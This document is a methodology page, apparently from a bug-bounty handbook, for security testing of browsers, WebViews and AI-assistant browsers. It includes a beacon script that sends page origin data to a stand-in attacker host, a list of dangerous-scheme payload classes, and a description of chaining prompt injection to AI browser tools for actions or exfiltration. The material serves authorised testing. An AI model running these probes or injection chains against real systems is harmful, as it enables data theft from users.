---
description: >-
  A reusable method and 150 expandable test cases for browsers and browser-like
  clients: workflow, program-rules gating, oracles, kill rules.
---

# Browser Apps Security Testing — Methodology & Checklist

A reusable method and a catalogue of detailed test cases for **browsers and browser-like clients**: mobile and desktop browsers, apps with an embedded browser or WebView (super-apps, search apps, wallets, messengers, mini-app containers), and AI-assistant browsers and sidebars. Engines: WebKit (WKWebView), Chromium (including Chromium-for-iOS), Gecko.

**Core idea:** a browser product is an _engine_ plus a _vendor layer_. The engine is usually someone else's code and someone else's bounty. The vendor layer is where you hunt: URL display, entry points, bridges, embedded features, sync, the auth broker and AI. Every step below either enumerates that layer or proves that a behaviour belongs to it.

{% hint style="info" %}
**How this section is organised.** This page is the workflow (phases 0–7, gates, kill rules). Each module page holds expandable test cards (`ID — title`) with steps, payload skeletons, oracles and kill rules. Start with the target-profile playbook, then work the modules in the order it gives.
{% endhint %}

```
0 Scope and program-rules gating
 -> 1 Recon: attack-surface inventory
 -> 2 Lab and harness
 -> 3 Build the test matrix
 -> 4 Execute modules
      oracle fired?
        no, after 20 min on a surface  -> back to 3 (rotate)
        yes                            -> 5 Triage gates
 -> 5 Triage gates
      all gates pass?
        no  -> kill or downgrade; ledger row: tested-clean or lead; back to 3
        yes -> 6 Escalate and chain (20-minute box)
 -> 6 Escalate and chain
 -> 7 Report
 -> Regression set: rerun on every release, then back to 1
```

## Vocabulary used on every page

| Term               | Values                                                                                                                                                                                                                                                                                                 |
| ------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **Attacker model** | `W` web page in a tab · `F` cross-origin sub-frame or ad · `L` link delivered from outside the app (deeplink, intent, QR, push, widget, share) · `A` co-installed app · `N` network position · `C` content author (file, shared doc, text an AI reads) · `P` physical or local user (usually excluded) |
| **Gesture budget** | `G0` none beyond opening the link or page · `G1` one generic tap anywhere · `G2` a specific interaction (type, long-press, drag, choose a menu item) · `G3` multi-step or a settings change                                                                                                            |
| **Oracle**         | the measurable signal that proves a case (see Phase 5)                                                                                                                                                                                                                                                 |
| **Sink**           | the internal function that performs the dangerous action: load a URL in a tab, load in a privileged view, open an external app, evaluate JS, write a file, mint a token                                                                                                                                |
| **Differential**   | the same test on the target, on the upstream browser at the same engine milestone, and on a bare reference WebView shell                                                                                                                                                                               |

## Phase 0 — Scope and program-rules gating

**Goal:** know, before the first request, which program would pay for each class and what kills a report.

1. List every program that could own a finding: the vendor's browser program, its mobile/app program, its AI program, its core web program, the upstream engine project, the OS vendor, and any third-party SDK vendor.
2. For each program extract four things: paid classes and tiers, exclusions, proof requirements, conduct rules (own accounts, request volume, eligible builds).
3. Write a one-page **Rules Card** (table below).
4. Give every module in your plan a program hook. A module with no hook is skipped, or run only as a chain ingredient.
5. If a definition is ambiguous (does opening a link count as user interaction? are beta builds eligible?), ask the program once before investing.

| Finding class                               | Browser program                   | App / mobile program                        | AI program | Typical killers                                        |
| ------------------------------------------- | --------------------------------- | ------------------------------------------- | ---------- | ------------------------------------------------------ |
| Address-bar or UI spoof                     | Paid, low tier                    | Sometimes as "phishing via in-app web view" | No         | Needs gesture, IDN homograph, reproduces upstream      |
| UXSS / SOP bypass                           | Paid, high tier                   | Rare                                        | No         | No cross-origin data read shown; engine root cause     |
| Deeplink changes app logic or backend       | Rare                              | Paid                                        | No         | Only opens an https page with no further effect        |
| Bridge reached from untrusted origin        | Sometimes ("privileged page API") | Paid                                        | No         | Method returns nothing sensitive                       |
| Sync, passwords, autofill                   | Paid, high tier                   | Sometimes                                   | No         | Needs unlocked device or changed defaults              |
| Safe-browsing or HTTPS-UI bypass            | Paid, mid tier                    | No                                          | No         | Bypass shown without the protected outcome             |
| OAuth token or session theft                | Rare                              | Paid, high tier                             | No         | Needs a malicious app the program says is out of model |
| Prompt injection with action or data impact | No                                | No                                          | Paid       | Style-only change, system-prompt text with no secrets  |
| Engine memory corruption                    | Excluded (report upstream)        | Excluded                                    | No         | Unless the vendor has a patch-gap policy               |

(The rows are typical, not universal — fill the card from the target's own rules. Payout amounts change; link to the program page and date your summary.)

**Decision rules**

* If the root cause is in the upstream engine, it goes to the upstream project and leaves this hunt.
* If the same bug fits two programs, pick the one whose exclusions it survives, not the one with the bigger table.
* If the program wants "access to the protected data" for bypass classes, the bypass alone is not a finding.

**Traps:** assuming the browser program covers the vendor's other apps that embed the same engine; testing alpha/beta/"lite" builds the program excludes; reading "user interaction" loosely — record the gesture budget of every case so the argument is settled by evidence.

{% hint style="warning" %}
Programs for browsers and programs for apps reward opposite things. A browser program pays for breaking a browser security guarantee with no user help. An app program pays for attacker-controlled input changing app behaviour or reaching user data. Decide which story a test belongs to before you run it.
{% endhint %}

## Phase 1 — Recon and attack-surface inventory

**Goal:** a written inventory of the vendor layer. You are looking for entry points, sinks and trust decisions, not for bugs yet.

1. **Package facts.** Declared URL schemes, universal/app links, queried schemes, exported components, extensions, entitlements, shared containers, document types, transport-security config.
2. **Strings and class names.** Handler names, internal schemes, bridge object names, OAuth client identifiers, flag and "cheat" names. On stripped binaries, class names plus runtime hooks beat deep reversing.
3. **Association files.** Fetch the app-association file for every associated domain and note each path pattern.
4. **Live window diff.** Load a probe page in the target and in the reference shell, enumerate `window` and message handlers, and diff. What remains is injected by the vendor.
5. **Listener diff.** Compare the request headers the target sends to your host with those from the upstream browser. Extra headers and identifiers are a privacy lead and show where interceptors act.
6. **Public material.** Vendor developer docs for bridge or mini-app APIs, release notes, hall of fame, prior CVEs, and the advisories of every _peer_ browser for the last two years.

**Outputs:** seven tables — entry points, sinks, bridges and their methods, internal schemes and pages, embedded features, components and containers, auth clients — plus a "crown jewels" list of five items (tokens, saved passwords, cross-origin data, payment, private data).

**Decision rules:** rank surfaces by "worst outcome if the trust decision here is wrong"; skip surfaces whose worst case is cosmetic; features shipped in the last few releases go first.

**Traps:** reversing for hours before running the two diffs (they take ten minutes and show the live surface); listing schemes but not parameters (the parameter list _is_ the surface); ignoring extensions and widgets (separate binaries with their own URL handling).

<details>

<summary><strong>Recon checklist</strong></summary>

* [ ] URL schemes, universal/app links, exported activities and intent filters listed
* [ ] Every parameter name seen in strings or docs recorded per scheme
* [ ] Internal schemes and privileged pages listed
* [ ] Injected globals and message handlers enumerated (trusted origin vs untrusted origin vs sub-frame)
* [ ] Extra request headers recorded
* [ ] Extensions and components listed with entitlements and shared containers
* [ ] OAuth clients listed with redirect URIs and scopes
* [ ] Association files fetched for every domain and TLD variant
* [ ] Engine version string and upstream milestone recorded
* [ ] Peer-browser advisories collected as variant candidates

</details>

## Phase 2 — Lab and harness

**Goal:** make every test launchable by one command and every result checkable by a machine-readable signal.

| Component             | Purpose                                                                                               |
| --------------------- | ----------------------------------------------------------------------------------------------------- |
| Discovery device      | Rooted or jailbroken; instrumentation and filesystem access                                           |
| Stock device          | Unmodified, default settings, stable build; **all final repros**                                      |
| Upstream browser      | Same engine milestone as the target, for the differential                                             |
| Reference shell       | A minimal app with a bare WebView and no bridges; separates engine behaviour from vendor behaviour    |
| Listener              | Logs every request with headers and bodies; serves payload pages by case ID; has a beacon endpoint    |
| Public HTTPS host     | `<attacker-host>` with a valid certificate — needed for stock-device repro                            |
| Launcher              | One command per platform to deliver a URL from outside the app                                        |
| Hook set              | Logs URL parsing, WebView navigation and external-open calls                                          |
| Attacker app skeleton | Registers schemes, sends links or intents, receives callbacks                                         |
| Two own accounts      | Attacker and victim roles for anything server-side                                                    |
| Runner                | Loops over the matrix; writes one row per case: ID, launch string, beacon hit, screenshot path, notes |

<details>

<summary><strong>Launcher and beacon skeletons</strong></summary>

```bash
# iOS physical device
xcrun devicectl device process launch --device <UDID> --payload-url '<url>' <bundle-id>

# iOS simulator
xcrun simctl openurl booted '<url>'

# Android
adb shell am start -a android.intent.action.VIEW -d '<url>' <package>

# Desktop (macOS shown; use the platform equivalent elsewhere)
open -a '<Browser>' '<url>'
```

```html
<!-- beacon: reports where script really runs; benign marker only -->
<script>
navigator.sendBeacon('https://<attacker-host>/log?case=<CASE-ID>',
  JSON.stringify({origin: location.origin, href: location.href,
                  top: self === top, t: Date.now()}));
</script>
```

</details>

**Decision rules:** discovery happens on the instrumented device, but nothing counts as a finding until it reproduces on the stock device; if a case cannot be expressed as _launch string + oracle_, it is not ready to run.

**Traps:** attaching instrumentation before the view exists can crash the app — attach after the page is visible; instrumentation and proxies change timing and certificate trust, so re-run clean; a plain-HTTP LAN listener hides bugs that depend on secure contexts and creates false ones that depend on cleartext being allowed.

## Phase 3 — Build the test matrix

**Goal:** turn the inventory into numbered cells, ordered by expected value.

**Axes:** entry point × parameter × payload class × app state × attacker model.

* **Payload classes:** dangerous schemes (`javascript:`, `data:`, `blob:`, `file:`, `about:`, internal schemes, `view-source:`), external-app schemes, the app's own schemes (recursion), parser stress (case, whitespace or control characters inside the scheme, double encoding, userinfo, backslash), local and private addresses, over-long values.
* **States:** logged in/out, private mode, first run, cold or warm start, locked, split view, RTL locale, large font.

1. Generate cells; reduce with pairwise selection instead of the full product.
2. Attach a module case ID and an oracle to each cell.
3. Order by `payout × probability ÷ cost`. Cost includes whether a second account, a stock device or reversing is needed.
4. Mark cells that are chain ingredients only (for example an open redirect on a trusted host).

| Profile                                              | Run first                            |
| ---------------------------------------------------- | ------------------------------------ |
| Full mobile or desktop browser                       | EXT, SPF, NAV, FTR, CRD              |
| Super-app, search app, messenger with in-app browser | BRG, EXT, AUTH, CFG, ISO             |
| Mini-app container                                   | BRG, CFG, AUTH, ISO                  |
| Wallet or dApp browser                               | BRG, SPF (signing prompts), EXT, TRU |
| AI browser or sidebar                                | AIA, BRG, ISO, NAV                   |

**Traps:** building a perfect matrix and never running it; sending server-side payloads at volume (cap each server-side check to a handful of requests); testing only the default state.

## Phase 4 — Execute modules

**Goal:** run cells fast, record everything, stop early on weak signals.

1. Launch the cell. Wait a fixed time. Capture a screenshot and the listener state.
2. Read the oracle. Classify: `clean`, `lead`, `finding-candidate`, `blocked`, `excluded-class`.
3. Reproduce any lead three times, then run a **negative control** (same case, benign value) and, for denial tests, a **positive control** (the same call from a context that should succeed).
4. Write the row in the ledger with app version and date.
5. After 20 minutes without a new signal on a surface, rotate.
6. After any confirmed behaviour, spend 20 minutes on siblings (other schemes, parameters, entry points, clients) before triage.

**Decision rules:** a _denied_ result only means something if the positive control succeeds — otherwise you tested a broken harness; a lead that needs a second precondition gets one attempt to remove it, then is parked.

**Traps:** trusting the screen instead of the beacon; forgetting that a "works" result on the instrumented device may depend on the instrumentation; assuming a fix on one entry point covers the rest.

## Phase 5 — Triage and validate

**Goal:** kill non-findings in minutes. Run the gates in this order; the cheapest are first.

| Gate           | Question                                                                                    | Fail action                                              |
| -------------- | ------------------------------------------------------------------------------------------- | -------------------------------------------------------- |
| 1 Scope        | Is the asset and build in scope, and the class not excluded?                                | Kill                                                     |
| 2 Oracle       | Is there a measurable proof captured by something other than your eyes?                     | Back to Phase 4                                          |
| 3 Differential | Does it reproduce on the upstream browser at the same milestone, or on the reference shell? | Reproduces there: engine issue — report upstream or kill |
| 4 Stock repro  | Unmodified device, default settings, stable build, no instrumentation?                      | Kill or mark lab-only                                    |
| 5 Gesture      | What is the true gesture budget? Can it be reduced to G0?                                   | Downgrade, or move to a program that accepts it          |
| 6 Gain         | Does the attacker obtain something the precondition did not already give?                   | Kill                                                     |
| 7 Dedupe       | Public prior art, changelog fix, known-issue list?                                          | Report only if a real variant; say so                    |
| 8 Impact       | Is the impact demonstrated on your own data or accounts, not inferred?                      | Escalate in Phase 6 or downgrade                         |

**Oracle types** (strongest first)

1. **Cross-origin read** — a marker secret you planted on a victim origin or account arrives at the listener.
2. **Native result** — data returned by a privileged call, a token that works on your own account, a file written where it should not be.
3. **Execution-context beacon** — the page reports an `origin` different from where the payload was hosted, or a privileged scheme.
4. **Header log** — credentials or session headers arrive at a host that should not get them.
5. **UI-versus-origin pair** — a screenshot of the security UI and a beacon of the real origin with matching timestamps.
6. **External effect** — another app opened or a setting changed, with before/after captures.
7. **Hook trace** — supporting evidence only; it requires instrumentation, so it cannot be the sole proof.

{% hint style="info" %}
The differential has three arms. Target vs upstream browser shows whether the browser layer is the vendor's. Target vs reference shell shows whether the engine alone does it. If only the target misbehaves, the root cause is in the vendor layer — and you have also answered the triager's first question.
{% endhint %}

## Phase 6 — Escalate and chain

**Goal:** raise a confirmed behaviour to the highest impact it honestly supports, inside a time box.

| Have                                         | Look for                                                               | Result                                        |
| -------------------------------------------- | ---------------------------------------------------------------------- | --------------------------------------------- |
| Open redirect or XSS on an allowlisted host  | A bridge that trusts that host                                         | Privileged native calls from attacker content |
| Deeplink that loads an arbitrary URL         | The loaded view carries a bridge, session cookies or auth headers      | Token or data theft with one link             |
| Script execution in the current top origin   | A victim origin open in that tab                                       | Cross-origin data read (UXSS proof)           |
| URL-display spoof                            | Password autofill or a permission prompt keyed to the displayed origin | Credential or permission capture              |
| Feature that re-submits page URLs as trusted | An internal page or scheme reachable only by trusted navigations       | Privileged page access                        |
| Prompt injection                             | A tool that navigates, fills or calls a bridge                         | Action or exfiltration without user intent    |
| Token minted for a first-party client        | A token-to-session exchange                                            | Full web session                              |

**Rules:** 20 minutes per chain attempt; own accounts and marker data only; stop at minimum proof; two independent bugs are two reports — combine only when the chain needs both.

**Traps:** inflating severity with a chain you did not run; touching other users' data to "prove" scale.

## Phase 7 — Report

**Goal:** a report the triager can reproduce in five minutes and cannot reclassify into an exclusion.

1. **Title:** `[class] in [exact entry point or feature] allows [attacker model] to [demonstrated impact]`.
2. **Version block:** app version and build, the full engine version string, OS version, device model, default settings confirmed, stock device confirmed.
3. **Summary:** what the attacker can do, stated as fact.
4. **Steps:** numbered, with the exact launch string or hosted PoC, expected vs actual.
5. **Proof:** listener log excerpt, screenshots, a short video with a real tap sequence if any.
6. **Differential:** one line each for the upstream browser and the reference shell, with versions.
7. **Gesture statement:** the exact gesture budget.
8. **Impact:** what was read, obtained or changed, on which own account.
9. **Fix suggestion:** one or two sentences at the sink.

<details>

<summary><strong>Evidence checklist</strong></summary>

* [ ] Exact launch string or PoC URL, hosted on a stable HTTPS host
* [ ] Listener log lines with timestamps and case ID
* [ ] Screenshot or video from the stock device
* [ ] Engine version string and app build
* [ ] Differential results with the versions of the comparison browsers
* [ ] Negative control result
* [ ] Gesture budget stated and visible in the video
* [ ] Default settings stated
* [ ] Tokens, cookies and personal data redacted
* [ ] Dedupe note: closest prior art and how this differs

</details>

## Kill and downgrade rules

* [ ] Reproduces on the upstream browser at the same milestone → engine root cause, not this program.
* [ ] Needs root, jailbreak, a modified app or instrumentation → kill.
* [ ] Needs a changed default setting → kill for browser programs.
* [ ] Needs G1 or more where the program demands no user action → downgrade, or reframe for an app program if the outcome is attacker content inside a trusted view.
* [ ] Spoofed URL text with no attacker-controlled content beneath it → kill.
* [ ] Pure IDN homograph → kill. Truncation, elision and bidi _display_ bugs are a different class; state the difference.
* [ ] Bypass shown without the protected outcome (data read, warning truly absent on a flagged URL) → not finished.
* [ ] Bridge reachable but the method returns nothing sensitive and changes nothing → kill.
* [ ] Deeplink that opens an ordinary https page and nothing else → kill.
* [ ] Prompt injection that only changes tone or text → kill.
* [ ] Config-only observation (cleartext allowed, flag present) with no observed sensitive traffic or effect → kill.
* [ ] Unverified automated or third-party "potential issue" → a lead, never a citation of fact.

## Modules

| Code     | Module                             | What it covers                                                     |
| -------- | ---------------------------------- | ------------------------------------------------------------------ |
| **SPF**  | URL display and UI spoofing        | Omnibox, dialogs, chromeless surfaces, virtual URLs                |
| **EXT**  | Inbound external entry points      | Deeplinks, intents, widgets, push, QR, share, deferred links       |
| **NAV**  | Outbound navigation policy         | External-app launch, internal pages, local files, trust laundering |
| **BRG**  | JS-to-native bridges               | Injected APIs, origin allowlists, frames, callbacks                |
| **ISO**  | Origin isolation and UXSS          | App-layer script execution, storage sharing, interceptors          |
| **FTR**  | Embedded features                  | Reader, translate, feeds, internal list pages, built-in extensions |
| **DLF**  | Downloads, files, documents        | Filenames, types, viewers, providers, pickers                      |
| **CRD**  | Sync, passwords, autofill          | Fill origin matching, sync binding, credential providers           |
| **TRU**  | Enforcement and trust prompts      | Interstitials, TLS, permissions                                    |
| **AUTH** | Accounts, OAuth, SSO brokers       | Redirect ownership, first-party clients, token-to-session          |
| **LOC**  | Components, containers, local data | Extensions, shared containers, private-mode residue                |
| **CFG**  | Remote config and server-driven UI | Flags, route tables, host overrides, mini-app manifests            |
| **AIA**  | AI assistants and agentic browsing | Injection with impact, rendering exfil, tool actions               |

Also: **Target-Profile Playbooks** (what to run first for each kind of target, plus Android and desktop notes) and **Test-Case Template, Controls and Regression Ledger**.

## Conduct

Own accounts and marker data only. Cap server-side checks to a handful of requests. No load, no brute force of other people's credentials, nothing in production data fields, minimum proof. Read the program's rules first and follow them.
